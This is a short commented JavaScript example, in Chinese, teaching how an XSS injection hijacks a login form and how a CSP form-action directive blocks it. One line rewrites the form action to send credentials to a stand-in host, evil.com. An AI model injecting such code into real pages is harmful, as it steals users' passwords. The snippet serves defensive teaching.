// 表單劫持攻擊範例
// 攻擊者透過 XSS 修改表單的 action 屬性

// 攻擊者注入的惡意程式碼
document.querySelector("form").action = "https://evil.com/collect"

// 護理人員在登入頁面輸入帳號密碼
// 按下送出之後，資料就被傳到攻擊者的伺服器了

// 防禦方式：使用 CSP 的 form-action
// Content-Security-Policy: form-action 'self'

// 這樣設定之後，就算攻擊者改了 form 的 action
// 瀏覽器也會拒絕把資料送到不在允許清單裡的網址

// Console 會顯示：
// Refused to send form data to 'https://evil.com/collect'
// because it violates the following Content Security Policy directive:
// "form-action 'self'"
